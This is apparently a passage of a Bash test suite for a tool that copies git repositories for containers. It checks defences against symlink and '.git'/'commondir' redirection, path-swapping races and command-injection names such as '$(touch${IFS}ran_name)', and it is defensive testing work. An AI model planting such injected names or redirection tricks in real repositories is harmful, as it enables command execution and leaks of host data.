WATCH=("$host")
for how in full sparse; do
  [[ "$how" == full ]] || { git -C "$O" sparse-checkout init --cone && git -C "$O" sparse-checkout set in; } >/dev/null 2>&1
  # The programs that write look at each path they are given, whatever the gate was asked for: it
  # lies in the copy, in the container's folder or in the temporary one, and no link is on the way.
  # By their real paths, as the script has them. make() itself names two by $TMP, which can be another
  # path to the same: a Mac's /var is a link, and its TMPDIR ends with a slash.
  mkdir -p "$TMP/guards" "$TMP/guarded"; rm -f "${TMP:?}/unguarded"
  for f in rm rmdir mkdir chmod touch cp chflags; do i="$(command -v "$f")" || continue
    printf '#!/usr/bin/env bash\nfor a; do\n  [[ "$a" == /* ]] || continue\n  for t in %q/copies %q; do [[ "$a" != "$t"/* ]] || break; t=""; done\n  [[ -n "$t" ]] || { echo "%s $a: elsewhere" >> %q; continue; }\n  way="$t" rest="${a#"$t"/}"; while [[ "$rest" == */?* ]]; do way+="/${rest%%%%/*}" rest="${rest#*/}"; [[ ! -L "$way" ]] || echo "%s $a: by a link" >> %q; done\ndone\nexec %q "$@"\n' \
      "$TMP_REAL" "$TMP/guarded" "$f" "$TMP/unguarded" "$f" "$TMP/unguarded" "$i" > "$TMP/guards/$f"; chmod +x "$TMP/guards/$f"; done
  WAS="$PATH"; PATH="$TMP/guards:$PATH"; TMPDIR="$TMP/guarded" LIMIT=600 make; PATH="$WAS"
  stands "anywhere: $how checkout" 'HEAD|.|main' 'HEAD|mod|-'
  is "anywhere: $how checkout: no program was given a path elsewhere, or by a link" "" "$(grep -vxF -e "touch $TMP/stamp: elsewhere" -e "mkdir ${C%/*}: elsewhere" "$TMP/unguarded" 2>/dev/null | sort -u | head -n 5)"
  is "anywhere: $how checkout: nothing of what the links lead to is in the copy" "" "$(find "$C" "$S" -type f -exec grep -l LEAK {} + | head -n 3)"
  is "anywhere: $how checkout: what stands there is the branch's" "" "$(for b in to_folder file folder; do for o in "${originals[@]}"; do for d in "${depths[@]}"; do i="w/$b/$o$d/p"
    [[ "$how" == sparse && ! -e "$C/$i" && ! -L "$C/$i" ]] || case "$b" in to_folder) [[ "$(readlink "$C/$i")" == "$host/folder" ]] ;; file) [[ "$(cat "$C/$i")" == main ]] ;; *) [[ "$(cat "$C/$i"/*)" == main ]] ;; esac || printf '%s ' "$i"; done; done; done)"
done
chmod -R u+rwX "$O/w" "$host/closed"

# And by chance: a branch and an original with links, files and folders of the same names, that
# lead to a folder of the host's, up, round, and nowhere. The seed is said, to make it again:
# COPY_MAKE_SEED=<seed> COPY_MAKE_ROUNDS=1.
pick() { local -a these=("$@"); REPLY="${these[RANDOM % $#]}"; }
grow() {  # <folder> <levels below it> <the way up from it> <kind>…
  local i kind path times=$(( RANDOM % 5 + 1 ))
  for (( i = 0; i < times; i++ )); do
    pick a b c.env ig .ai-containers A hooks modules x y; path="$1/$REPLY"; [[ ! -e "$path" && ! -L "$path" ]] || continue
    pick "${@:4}"; kind="$REPLY"
    if [[ "$kind" == link ]]; then pick "$chance/x" "$chance/z" "$chance/x/f" "$chance/none" "$chance/x/y" .git/hooks .git .. . "$O/a" "$3../chance/x" "$3../../../chance/z"; ln -s "$REPLY" "$path"
    elif [[ "$kind" == file ]] || (( $2 == 0 )); then printf '%s\n' "$(( RANDOM % 3 ))" > "$path"
    else mkdir "$path"; grow "$path" "$(( $2 - 1 ))" "$3../" "${@:4}"; fi
  done
}
chance="$TMP/chance"; mkdir -p "$chance"/{x/y,z}; for f in x/f x/y/a x/a.env z/config z/HEAD z/objects; do printf 'host\n' > "$chance/$f"; done; chmod 710 "$chance/x/y"; chmod 500 "$chance/z"
seed="${COPY_MAKE_SEED:-$(( RANDOM * 32768 + RANDOM ))}"
for (( round = 0; round < ${COPY_MAKE_ROUNDS:-8}; round++, seed++ )); do
  world "chance_$seed"; WATCH=("$chance"); RANDOM=$seed; pick '' a /b/ x/; printf '*.env\n/ig/\n%s\n' "$REPLY" > "$O/.gitignore"; grow "$O" 3 ../ link file folder folder
  g "$O" add -A -f; g "$O" commit -qm chance; g "$O" push -q origin main; g "$O" checkout -q --orphan other; g "$O" rm -rqf --cached .; find "$O" -mindepth 1 -maxdepth 1 ! -name .git -exec rm -rf {} +
  if (( RANDOM % 10 < 6 )); then printf '*\n!.gitignore\n' > "$O/.gitignore"; else printf '*.env\n/ig/\n/a\n/b\n/x\n' > "$O/.gitignore"; fi; g "$O" add .gitignore; g "$O" commit -qm other; grow "$O" 3 ../ link file file folder folder
  while IFS= read -r -d '' f; do (( RANDOM % 10 >= 3 )) || { pick 777 555 700 755; chmod "$REPLY" "$f"; }; done < <(find "$O" -depth -mindepth 1 -name .git -prune -o -type d -print0)
  make
  is "chance: with the seed $seed there is a copy like any other, and what the links lead to is as it was" "0 HEAD|.|main DONE " "$RC $("$JUDGE" "$C" 2>&1 | tr '\t\n' '| ')$(c status --porcelain | head -n 3)"
  find "$O" -type d -exec chmod u+rwx {} + 2>/dev/null
done
chmod 700 "$chance/z"

# ── Originals that are not a plain clone ─────────────────────────────────────

world main_of_wt; O="$TMP/orig/main_of_wt"; printf '/notes\n' >> "$O/.git/info/exclude"; g "$O" worktree add -q "$TMP/orig/linked_worktree" -b wt-x
WATCH=("$O"); O="$TMP/orig/linked_worktree"; printf 'x\n' > "$O/its.env"; printf 'x\n' > "$O/notes"; printf 'x\n' >> "$O/a.txt"
make
stands "linked_worktree_as_original: a whole repository on the default branch"
[[ -d "$C/.git" && ! -L "$C/.git" ]] && pass "linked_worktree_as_original: .git is a folder" || fail "linked_worktree_as_original: .git is no folder"
is "linked_worktree_as_original: and nothing is said" "" "$(said)"
is "linked_worktree_as_original: with the files it ignores" "xx" "$(cat "$C/its.env" "$C/notes" | tr -d '\n')"

git init -q --bare "$TMP/orig/bare.git"; g "$TMP/orig/bare.git" remote add origin "$TMP/world.git"; g "$TMP/orig/bare.git" config remote.origin.fetch '+refs/heads/*:refs/remotes/origin/*'
g "$TMP/orig/bare.git" fetch -q origin; g "$TMP/orig/bare.git" worktree add -q "$TMP/orig/of_bare" -b x origin/main; WATCH=("$TMP/orig/bare.git"); O="$TMP/orig/of_bare"
make
stands "linked_worktree_as_original: one of a bare repository"

world separate; mv "$O/.git" "$TMP/orig/separate.git"; printf 'gitdir: %s\n' "$TMP/orig/separate.git" > "$O/.git"; WATCH=("$TMP/orig/separate.git")
make
refused "separate: its git directory lies elsewhere, and does not name this folder" 5 "" "config core.worktree"
g "$O" config core.worktree "$O"
make
stands "separate: its git directory lies elsewhere, and names this folder"
"$SCRIPT" "$O" "$TMP/orig/separate.git/copy" >"$TMP/out" 2>"$TMP/err"
is "dest: one inside the original's git directory is refused" "1 ERROR:  " "$? $(cut -c1-6 "$TMP/err") $(ls -d "$TMP/orig/separate.git/copy" 2>/dev/null) "
# In a folder that was no repository, a container can write a .git file that names any one.
for f in .git .git/worktrees/tree; do
  world "theirs${f//\//_}"; commit_in "$O" secret.txt LEAK; g "$O" push -q origin main; g "$O" config user.name LEAK; g "$O" worktree add -q "$TMP/orig/tree" -b wt-x; other="$O"; WATCH=("$other")
  O="$TMP/orig/shared${f//\//_}"; mkdir "$O"; printf 'gitdir: %s/%s\n' "$other" "$f" > "$O/.git"
  make
  refused "theirs: a .git file that names another repository's $f" 5 "" " container can have written that"
  g "$other" worktree remove --force "$TMP/orig/tree"; g "$other" branch -D wt-x
done

# Any git directory can say in its commondir where the branches, the objects and the settings
# are. A container can have written that of a directory in the original, of a linked
# worktree's, and of a submodule's.
world others; commit_in "$O" secret.txt LEAK; g "$O" push -q origin main; g "$O" config user.name LEAK; other="$O"
world common_file; WATCH=("$other"); rm -rf "${O:?}/.git"; mkdir "$O/g"; printf 'gitdir: g\n' > "$O/.git"; cp "$other/.git/HEAD" "$O/g/HEAD"; printf '%s/.git\n' "$other" > "$O/g/commondir"
make
refused "common: a .git file, and in the original a directory whose commondir names another repository" 5 "" "another repository"
printf '%s/.git\n' "$O" > "$O/g/gitdir"
make
refused "common: the same with a gitdir that names this folder" 5 "" "another repository"
world common_main; g "$O" worktree add -q "$TMP/orig/common_wt" -b wt-x; WATCH=("$O" "$other"); main="$O"; O="$TMP/orig/common_wt"
make
stands "common: a linked worktree, as it is"
printf '%s/.git\n' "$other" > "$main/.git/worktrees/common_wt/commondir"
make
refused "common: a linked worktree's directory whose commondir names another repository" 5 "" "another repository"
g "$other" worktree add -q "$TMP/orig/others_wt" -b wt-y; mkdir "$TMP/orig/taken"; O="$TMP/orig/taken"; printf 'gitdir: %s/.git/worktrees/others_wt\n' "$other" > "$O/.git"
make
refused "common: a .git file that names another folder's worktree" 5 "" "another repository"
world common_super; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; WATCH=("$O" "$other"); super="$O"; O="$O/lib"; g "$O" checkout -q main
make
stands "common: a submodule's checkout, as it is"
g "$O" sparse-checkout init --cone
make
stands "common: the same with a sparse checkout, for which git has moved the setting that names it"
printf '%s/.git\n' "$other" > "$super/.git/modules/lib/commondir"
make
refused "common: a submodule's directory whose commondir names another repository" 5 "" "another repository"

# The same for a moment only, again and again: the original's own path, its .git, or the
# commondir in that leads to another repository for some milliseconds. A launch says which folder
# it has looked at. There is a copy of that one then, or none.
world whose; commit_in "$O" mine.txt; g "$O" push -q origin main; id="$(number "$O")"; made=0
for f in "" /.git /.git/commondir; do
  if [[ "$f" == */commondir ]]; then there="printf '%s\n' '$other/.git' > '$O$f'" back="rm -f '$O$f'"
  else there="mv '$O$f' '$O.was' && ln -s '$other$f' '$O$f'" back="rm -f '$O$f' && mv '$O.was' '$O$f'"; fi
  for (( i = 0; i < 12; i++ )); do
    rm -f "${TMP:?}/enough"; bash -c "while [[ ! -e '$TMP/enough' ]]; do $there; sleep 0.0$(( i % 4 + 1 )); $back; sleep 0.0$(( i * 7 % 9 + 1 )); done" & turner=$!
    C="$TMP/copies/whose.$(( ++RUNS ))" S="$TMP/copies/whose.$RUNS.side"; p_timeout 60 "$SCRIPT" --original-id="$id" --for-container="$S" "$O" "$C" >"$TMP/out" 2>"$TMP/err"; RC=$?
    : > "$TMP/enough"; wait "$turner"
    [[ -z "$(leaks)" ]] || fail "whose: ${f:-the original itself} leads elsewhere now and then: something of that is in the copy: $(leaks | head -n 3 | tr '\n' ' ')"
    [[ "$RC" != 0 ]] || { made=$(( made + 1 )); [[ "$(cat "$C/mine.txt")" == mine.txt ]] || fail "whose: ${f:-the original itself}: a copy without its files"; }
    [[ "$RC" == 0 || ( ! -e "$C" && ! -e "$S" ) ]] || fail "whose: ${f:-the original itself}: half a copy is left"
  done
  pass "whose: ${f:-the original itself} leads elsewhere now and then, 12 times, and nothing of that comes"
done
(( made > 0 )) && pass "whose: there were copies all the same" || fail "whose: there was no copy at all: $(said)"

# By chance that meets a moment between two steps once in some hundred runs. So here .git, or its
# refs alone, is away at each moment at which a folder is entered: from the end of one program that
# the script calls to the next. That is where the next one is stat, which is asked about a folder
# once it is held, or a head before it, which starts beside that and writes down what is found. A
# folder is asked before and after it is read, and moving refs changes .git: so refs is away for
# some calls, over both questions.
#   The server's branch is in packed-refs at the state of the clone, and newer in refs/ by a push:
# without refs/ the older state looked like all there is, and the copy was made of that, with
# status 0. The hooks were missing without a word in the same way.
world steps; commit_in "$O" mine.txt; g "$O" push -q origin main; printf '#!/bin/sh\n' > "$O/.git/hooks/pre-commit"; chmod +x "$O/.git/hooks/pre-commit"
[[ -f "$O/.git/packed-refs" && -f "$O/.git/refs/remotes/origin/main" ]] || { printf 'SCAFFOLD-FAILED: steps: the branch is not in both places\n'; exit 1; }
STEPS="$TMP/steps"; mkdir -p "$STEPS/bin"; tip="$(git -C "$O" rev-parse HEAD)"
for f in head mkdir stat wc; do
  # Each notes its call, puts back what is away, and is the real one; after the call that is asked
  # for it takes it away. One at a time: a folder is a lock that every system has. The names are its own: the
  # script hands awk some of its variables.
  cat > "$STEPS/bin/$f" <<STEP
#!/bin/bash
until /bin/mkdir "$STEPS/lock" 2>/dev/null; do /bin/sleep 0.002; done
step_n=\$(( \$(/bin/cat "$STEPS/n") + 1 )); echo "\$step_n" > "$STEPS/n"; echo "\$step_n $f" >> "$STEPS/calls"; . "$STEPS/what"
[[ ! -e "$STEPS/away" || "\$step_n" -lt "\$step_back" ]] || /bin/mv "$STEPS/away" "$O/\$step_away"
/bin/rmdir "$STEPS/lock"
[[ "\$step_n" == "\$step_at" ]] || exec "$(command -v "$f")" "\$@"
"$(command -v "$f")" "\$@"; step_rc=\$?
/bin/mv "$O/\$step_away" "$STEPS/away"
exit "\$step_rc"
STEP
  chmod +x "$STEPS/bin/$f"
done
step() {  # <what is away> <after which call> [<for how many calls>]
  printf 'step_away=%q step_at=%q step_back=%q\n' "$1" "$2" "$(( $2 + ${3:-1} ))" > "$STEPS/what"; echo 0 > "$STEPS/n"; : > "$STEPS/calls"
  C="$TMP/copies/steps.$(( ++RUNS ))" S="$TMP/copies/steps.$RUNS.side"
  PATH="$STEPS/bin:$PATH" p_timeout 120 "$SCRIPT" --for-container="$S" "$O" "$C" >"$TMP/out" 2>"$TMP/err"; RC=$?
  [[ ! -e "$STEPS/away" ]] || mv "$STEPS/away" "$O/$1"
}
step .git 0; is "steps: with nothing away there is a copy" "0 $tip" "$RC $(git -C "$C" rev-parse HEAD 2>&1)"
moments="$(awk '$2 == "stat" { n = last == "head" ? $1 - 2 : $1 - 1; if (n > 0) print n } { last = $2 }' "$STEPS/calls" | sort -nu)"
for f in .git .git/refs; do
  n=0 made=0 bad="" long=1; [[ "$f" == .git ]] || long=9
  for i in $moments; do
    step "$f" "$i" "$long"; n=$(( n + 1 ))
    if [[ "$RC" == 0 ]]; then
      made=$(( made + 1 ))
      [[ "$(git -C "$C" rev-parse HEAD refs/remotes/origin/main 2>&1 | tr '\n' ' ')" == "$tip $tip " && "$(cat "$C/mine.txt" 2>&1)" == mine.txt && -x "$S/hooks/pre-commit" ]] || bad+="; after call $i: a copy that is not whole"
    elif [[ -e "$C" || -e "$S" ]]; then bad+="; after call $i: half a copy is left"; fi
    chmod -R u+rwX "$C" "$S" 2>/dev/null; rm -rf "${C:?}" "${S:?}"
  done
  (( n >= 20 && made > 0 )) && [[ -z "$bad" ]] && pass "steps: $f is away at each of $n moments: a whole copy, or none" || fail "steps: $f is away at each of $n moments, with $made copies${bad}"
done

world partial_from; mkdir "$O/d"; for f in 1 2 3; do commit_in "$O" "d/$f" "$f"; done; commit_in "$O" a.txt later; g "$O" push -q origin main; git -C "$R" config uploadpack.allowFilter true
O="$TMP/orig/partial"; clone "file://$R" "$O" --filter=blob:none
make
stands "partial_clone"
is "partial_clone: it is one too, for a container" "true blob:none" "$(s remote.origin.promisor) $(s remote.origin.partialCloneFilter)"
# git asks a promisor by itself, wherever it lacks an object: an editor's history would start ssh
# to an address that a container can have written.
printf '#!/bin/sh\necho ssh >> "%s"\nexit 1\n' "$TMP/ran" > "$TMP/bin/ssh-asks"; chmod +x "$TMP/bin/ssh-asks"; rm -f "${TMP:?}/ran"; git config --file "$C/.git/config" remote.origin.url ssh://git@example.invalid/x.git
for f in 'log -1 --stat' 'log -p' 'blame a.txt' 'show HEAD~4:a.txt' status 'diff HEAD~3' 'fsck' 'gc'; do GIT_CONFIG_GLOBAL=/dev/null GIT_SSH_COMMAND="$TMP/bin/ssh-asks" git -C "$C" $f; done >/dev/null 2>&1
unspied "partial_clone: on the host git asks nobody for what is missing"
[[ "$(said)" == "WARNING: a partial clone: git on the host cannot show older versions here; the container can"*" " && "$(wc -l < "$TMP/err")" -eq 1 ]] && pass "partial_clone: which is said" || fail "partial_clone: which is said: $(said)"
mounted; is "partial_clone: a container gets what it does not have" "a.txt" "$(c show HEAD~4:a.txt)"
commit_in "$TMP/orig/partial_from" a.txt newest; g "$TMP/orig/partial_from" push -q origin main; g "$O" fetch -q
make
refused "partial_clone: files of the default branch that only the remote has" 5 "" " HEAD origin/main"
git -C "$O" diff --stat HEAD origin/main >/dev/null 2>&1
make
stands "partial_clone: the command it names brings them"

world shallow_from; commit_in "$O" b.txt; commit_in "$O" c.txt; g "$O" push -q origin main; O="$TMP/orig/shallow"; clone "file://$R" "$O" --depth 1
make
stands "shallow"
is "shallow: as deep as the original" "true 1" "$(c rev-parse --is-shallow-repository) $(c rev-list --count HEAD)"
mounted; g "$C" fetch -q --unshallow; is "shallow: and can be made whole" "$(git -C "$R" rev-list --count main)" "$(c rev-list --count HEAD)"

# Branches whose names differ in their letters alone. A clone has them in one file;
# as files of their own, macOS could not hold them.
world letters; at="$(git -C "$R" rev-parse main)"; for b in main Fix fix/x FIX/y; do printf '%s refs/heads/%s\n' "$at" "$b"; done > "$R/packed-refs"
rm -rf "${O:?}"; clone "$R" "$O"
make
stands "letters: branches that some file systems take for one"
is "letters: each of them is there" "$(git -C "$R" for-each-ref --format='%(refname:lstrip=2)' refs/heads | tr '\n' ' ')" "$(c for-each-ref --format='%(refname:lstrip=3)' refs/remotes/origin | grep -v '^HEAD$' | tr '\n' ' ')"

for format in ref-format=reftable object-format=sha256; do
  name="${format#*=}"
  if git init -q --bare "--$format" "$TMP/remote/$name.git" 2>/dev/null; then
    O="$TMP/orig/$name" R="$TMP/remote/$name.git" WATCH=(); git init -q "--$format" "$O"; commit_in "$O" a.txt; g "$O" tag v1; g "$O" remote add origin "$R"; g "$O" push -q origin main v1; g "$O" remote set-head origin -a
    make
    stands "formats: an original in $name"
    is "formats: its history is there" "$(git -C "$O" rev-parse origin/main v1)" "$(c rev-parse HEAD v1)"
    is "formats: a copy's refs are files, which every git reads" "" "$(c config --local extensions.refStorage)"
  else skip "formats: this git does not know $name"; fi
done

# Whatever the caller's shell and git are set to.
# A reftable's list names files, and git goes where these lead.
if git init -q --ref-format=reftable "$TMP/reftable" 2>/dev/null; then
  for f in '../../../elsewhere/x.ref' pipe '.hidden' ''; do
    world "reftable_${#f}"; git init -q --ref-format=reftable "$O.new"; mv "$O" "$O.was"; mv "$O.new" "$O"; g "$O" remote add origin "$R"; g "$O" fetch -q; g "$O" checkout -q -b main origin/main; g "$O" remote set-head origin main
    if [[ -n "$f" ]]; then printf '%s\n' "$f" >> "$O/.git/reftable/tables.list"; [[ "$f" != pipe ]] || mkfifo "$O/.git/reftable/pipe"; fi
    LIMIT=20 make
    if [[ -n "$f" ]]; then refused "reftable: its list names $f" 5 "" "$([[ "$f" == pipe ]] && echo '/reftable/pipe is no file' || echo '/reftable/tables.list names something else than a file beside it')"; else stands "reftable: as git writes it"; fi
  done
else skip "reftable: no git here that can make one"; fi
# With another version in the settings than the object format needs.
world old_version; git init -q --object-format=sha256 "$O.new"; mv "$O" "$O.was"; mv "$O.new" "$O"; git init -q --bare --object-format=sha256 "$R.new"; g "$O" remote add origin "$R.new"; commit_in "$O" a.txt; g "$O" push -q origin main; g "$O" fetch -q; g "$O" remote set-head origin main; git config --file "$O/.git/config" core.repositoryformatversion 0
make
is "old_version: the copy has the version that its objects need" "0 1 1 sha256 a.txt" "$RC $(git config --file "$C/.git/config" core.repositoryformatversion) $(s --get-all core.repositoryformatversion) $(c rev-parse --show-object-format) $(c ls-files)"
# A filter of the user's runs in his language, though the script does not.
world their_language; globally filter.up.smudge 'cat >/dev/null; echo "${LC_ALL:-$LC_CTYPE}"'; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main
LC_ALL="${utf8:-C}" make
is "their_language: a filter's" "0 ${utf8:-C}" "$RC $(cat "$C/b.up")"
# The user's own settings: those that say how a repository is written count for others, not here.
world users_own; globally core.preferSymlinkRefs true; globally core.logAllRefUpdates always; globally core.sharedRepository 0666; globally index.version 4; globally core.autocrlf true; globally user.useConfigOnly true; printf 'x\n' > "$O/1.env"; commit_in "$O" b.txt b; g "$O" push -q origin main
make
git config --file "$TMP/gitconfig" --unset core.autocrlf
stands "users_own: the copy is a repository"
is "users_own: how lines end counts" "$(printf 'b\r\n' | od -An -c)" "$(od -An -c "$C/b.txt")"
world surroundings; git config --file "$TMP/gitconfig" init.defaultRefFormat reftable; git config --file "$TMP/gitconfig" init.templateDir "$TMP/template"; git config --file "$TMP/gitconfig" submodule.recurse true
git config --file "$TMP/gitconfig" user.useConfigOnly true; mkdir -p "$TMP/template/hooks"; printf 'x\n' > "$TMP/template/planted"
( export GIT_DIR="$TMP/world/.git" GIT_WORK_TREE="$TMP/world" GIT_INDEX_FILE="$TMP/no.index" GIT_OBJECT_DIRECTORY="$TMP/no.objects" CDPATH="$TMP" GIT_DEFAULT_HASH=sha256 GIT_DEFAULT_REF_FORMAT=reftable GIT_TEMPLATE_DIR="$TMP/template"
  unset GIT_AUTHOR_NAME GIT_AUTHOR_EMAIL GIT_COMMITTER_NAME GIT_COMMITTER_EMAIL; make; printf '%s\n' "$RC" "$C" "$S" > "$TMP/surroundings" ); { read -r RC; read -r C; read -r S; } < "$TMP/surroundings"; OUT=""
for k in init.defaultRefFormat init.templateDir submodule.recurse user.useConfigOnly; do git config --file "$TMP/gitconfig" --unset "$k"; done
stands "surroundings: variables and settings that point git elsewhere"
is "surroundings: it is a copy of the folder named" "$R" "$(s remote.origin.url)"
no_file "surroundings: nothing of a template" .git/planted
no_file "surroundings: no reftable" .git/reftable

# ── Names ────────────────────────────────────────────────────────────────────

world "it's ü [x] *"; g "$O" checkout -qb "dév/ü'x"; g "$O" push -q origin "dév/ü'x"; g "$O" remote set-head origin "dév/ü'x"
mkdir -p "$O/ignored/a b" "$O/vendor/[y]*"; printf 'x\n' > "$O/ignored/a b/ü'"$'\n''1'; ln -s "$O/a.txt" "$O/ignored/abs"; git init -q "$O/vendor/[y]*/z"; printf 'x\n' > "$O/vendor/[y]*/-r"; printf 'x\n' > "$O/-f.env"
make
stands "odd_names: a space, an apostrophe, ü, [, * in the path, the branch and the files" "HEAD|.|dév/ü'x"
is "odd_names: ignored files with odd names" "xxx" "$(cat "$C/ignored/a b/ü'"$'\n''1' "$C/vendor/[y]*/-r" "$C/-f.env" | tr -d '\n')"
no_file "odd_names: a link into such an original" ignored/abs
no_file "odd_names: a repository under such a name" 'vendor/[y]*/z'

# Names that are commands, wherever a repository has names: none of them is run.
run='$(touch${IFS}ran_name)' sub='x[$(touch${IFS}ran_name)]'; mkdir "$TMP/here"
world names_run; for f in "$run" "$sub" "a$run/$sub"; do commit_in "$O" "$f"; done; printf '*.up filter=%s\n' "$run" > "$O/.gitattributes"; commit_in "$O" .gitattributes "*.up filter=$run"; commit_in "$O" "$sub.up"
g "$O" submodule add -q --name "$run" "$TMP/remote/leaf.git" "mod$sub"; g "$O" commit -qm mod; g "$O" tag "$run"; g "$O" push -q origin main "main:feat/$run"; g "$O" fetch -q
mkdir -p "$O/node_modules/$sub/$run" "$O/a$run/node_modules" "$O/.git/git-crypt/$run"; for f in "node_modules/$sub/$run/$sub" "a$run/node_modules/$run" "a$run/$sub.env" "$run.env" ".git/git-crypt/$run/$sub"; do printf 'x\n' > "$O/$f"; done
ln -s "$O/$run" "$O/node_modules/$sub/$run/link"; git init -q "$O/vendor/$sub"; printf 'x\n' > "$O/vendor/$run"; printf '#!/bin/sh\n' > "$O/.git/hooks/$run"
g "$O" config "filter.$run.clean" cat; g "$O" config "filter.$run.smudge" cat; g "$O" config include.path ../mine.conf; git config --file "$O/mine.conf" "filter.$sub.smudge" cat; g "$O" config "x.$sub.y" z; g "$O" config "remote.$sub.url" git@example.invalid:x.git; g "$O" config "branch.$run.merge" x
cd "$TMP/here" || exit 1; make; cd "$TMP" || exit 1
stands "names: that are commands" 'HEAD|.|main'
is "names: all of it is there" "xxxxx" "$(cat "$C/node_modules/$sub/$run/$sub" "$C/a$run/node_modules/$run" "$C/a$run/$sub.env" "$C/$run.env" "$C/vendor/$run" 2>&1 | tr -d '\n')"
is "names: which did not run" "" "$(find "$TMP" "$C" -name ran_name)"

# ── What is not copied ───────────────────────────────────────────────────────

O="$TMP/orig/not_git"; mkdir -p "$O/.git"
make
refused "not_git" 3 not-git ""
world not_top; mkdir -p "$O/inside"; O="$O/inside"
make
refused "not_top" 3 not-top ""
O="$TMP/world.git"
make
refused "not_top: a bare repository" 3 not-top ""
world no_origin; g "$O" remote rename origin upstream
make
refused "no_origin" 3 no-origin ""
# Settings that git cannot read say nothing of the kind: for that word the original is shared.
world damaged_config; cp "$O/.git/config" "$TMP/damaged"; printf '[remote "origin\n' >> "$O/.git/config"
make
refused "damaged_config: git cannot read it" 5 "" "/orig/damaged_config/.git/config cannot be read: \"fatal: bad config line "
cp "$TMP/damaged" "$O/.git/config"; g "$O" config core.bare perhaps
make
refused "damaged_config: a word that is neither yes nor no" 5 "" "git cannot say what core.worktree or core.bare is in "
cp "$TMP/damaged" "$O/.git/config"; printf 'x[\n' > "$O/.git/config.worktree"
make
stands "damaged_config: one that git does not read either"
g "$O" config extensions.worktreeConfig true; make
refused "damaged_config: nor that beside it" 5 "" "/orig/damaged_config/.git/config.worktree cannot be read: \"fatal: bad config line 1"
O="$TMP/orig/not_there"
OUT="$("$SCRIPT" "$O" "$C" 2>"$TMP/err")"; RC=$?
refused "no such original" 1 "" "ERROR:"

world dest; C="$TMP/copies/there"; mkdir "$C"; printf 'mine\n' > "$C/x"
"$SCRIPT" "$O" "$C" >"$TMP/out" 2>"$TMP/err"; is "dest: one that is there is refused and left alone" "1 mine ERROR:" "$? $(cat "$C/x") $(cut -c1-6 "$TMP/err")"
"$SCRIPT" "$O" "$TMP/copies/no/such" >"$TMP/out" 2>"$TMP/err"; is "dest: its folder has to be there, and is named" "1 ERROR: $TMP/copies/no/" "$? $(cut -c1-6 "$TMP/err") $(sed 's/.*: //' "$TMP/err")"
"$SCRIPT" "$O" "$O/ignored/copy" >"$TMP/out" 2>"$TMP/err"; rc=$?; mkdir "$O/ignored"
"$SCRIPT" "$O" "$O/ignored/copy" >"$TMP/out" 2>"$TMP/err"; is "dest: one inside the original is refused" "1 1 ERROR:  " "$rc $? $(cut -c1-6 "$TMP/err") $(ls -A "$O/ignored") "
# An empty path, which a plain cd takes for the folder it is in: here a repository.
C="$TMP/copies/of_nothing"
( cd "$O" && "$SCRIPT" "" "$C" ) >"$TMP/out" 2>"$TMP/err"; is "an original without a name is refused, and that is said" "1 ERROR: empty " "$? $(cut -c1-6 "$TMP/err") $(grep -o empty "$TMP/err") $(cat "$TMP/out")$(ls -d "$C" 2>/dev/null)"
( cd "$TMP/copies" && "$SCRIPT" "$O" "" ) >"$TMP/out" 2>"$TMP/err"; is "dest: one without a name is refused, and that is said" "1 ERROR: empty" "$? $(cut -c1-6 "$TMP/err") $(grep -o empty "$TMP/err")"
"$SCRIPT" --help >"$TMP/out" 2>"$TMP/err"; is "--help" "0 Usage" "$? $(cut -c1-5 "$TMP/out" | head -n 1)"
"$SCRIPT" "$O" >"$TMP/out" 2>"$TMP/err"; is "dest: none is given" "1 Usage" "$? $(cut -c1-5 "$TMP/err" | head -n 1)"
world main_of_worktree; f="$O"; O="$TMP/orig/linked_here"; g "$f" worktree add -q "$O" -b linked
for C in "$f/.git/copy" "$f/.git/worktrees/copy"; do
  "$SCRIPT" "$O" "$C" >"$TMP/out" 2>"$TMP/err"; is "dest: one inside the git directory of a worktree's repository is refused: ${C#"$f/"}" "1 ERROR: the copy would lie inside the original gone" "$? $(sed 's/: [^:]*$//' "$TMP/err") $([[ -e "$C" ]] || echo gone)"
done
world works_elsewhere; mkdir "$TMP/orig/its_files"; g "$O" config core.worktree "$TMP/orig/its_files"
make
refused "not_top: core.worktree names another folder" 3 not-top ""

# ── Something goes wrong half way ────────────────────────────────────────────

# stub <text>: a cp that is found first; $REAL is the system's own.
REAL="$(command -v cp)"
stub() { printf '#!/usr/bin/env bash\nREAL=%q TMP=%q O=%q\n%s\n' "$REAL" "$TMP" "$O" "$1" > "$TMP/stub/cp"; chmod +x "$TMP/stub/cp"; }
with_stub() { local PATH="$TMP/stub:$PATH"; make; }
mkdir "$TMP/stub"
# full, not_full: from here on the df that is found there says that the disk is full, or none is.
full() { printf '#!/bin/sh\nprintf "Filesystem 1024-blocks Used Available Capacity Mounted on\\n/dev/x y 100 100 0 100%%%% /a b\\n"\n' > "$TMP/stub/df"; chmod +x "$TMP/stub/df"; }
not_full() { rm -f "${TMP:?}/stub/df"; }
# The stat that the script takes: see STAT there.
STAT="$(command -v gnustat || command -v stat)"

world no_space; g "$O" config remote.origin.url https://user:hunter2@example.invalid/x.git; stub 'echo "cp: x: No space left on device" >&2; exit 1'
with_stub
refused "no_space: only a message says so, and that is no proof" 5 "" "No space left on device"
if [[ "$OSTYPE" != darwin* ]]; then
  # Room there is, but for no further file.
  printf '#!/bin/sh\ncase "$1" in -Pi) printf "Filesystem Inodes IUsed IFree IUse%%%% Mounted on\\n/dev/x 100 97 3 97%%%% /a b\\n" ;; *) exec %q "$@" ;; esac\n' "$(command -v df)" > "$TMP/stub/df"; chmod +x "$TMP/stub/df"
  with_stub
  refused "no_space: a disk that has room for no more files" 1 "" "No space left on device"; not_full
fi
full; with_stub
refused "no_space" 1 "" "No space left on device"
[[ "$(said)" == *"ERROR: there is no room on the disk of /"* ]] && pass "no_space: which disk is said" || fail "no_space: which disk is said: $(said)"
[[ "$(said)" != *hunter2* ]] && pass "no_space: no word of the password in the URL" || fail "no_space: $(said)"
# Later on, with a folder in the half copy that nobody may write to.
printf 'x\n' > "$O/1.env"; mkdir -p "$O/ignored/ro"; printf 'x\n' > "$O/ignored/ro/f"; chmod 555 "$O/ignored/ro"
stub '"$REAL" "$@" || exit; case "$*" in *ignored*) echo "cp: x: No space left on device" >&2; exit 1 ;; esac'
with_stub
refused "no_space: while the ignored files are copied" 1 "" "No space left on device"
chmod 755 "$O/ignored/ro"; not_full
# cp itself is told how large a file may be, so that none without an end fills the disk first.
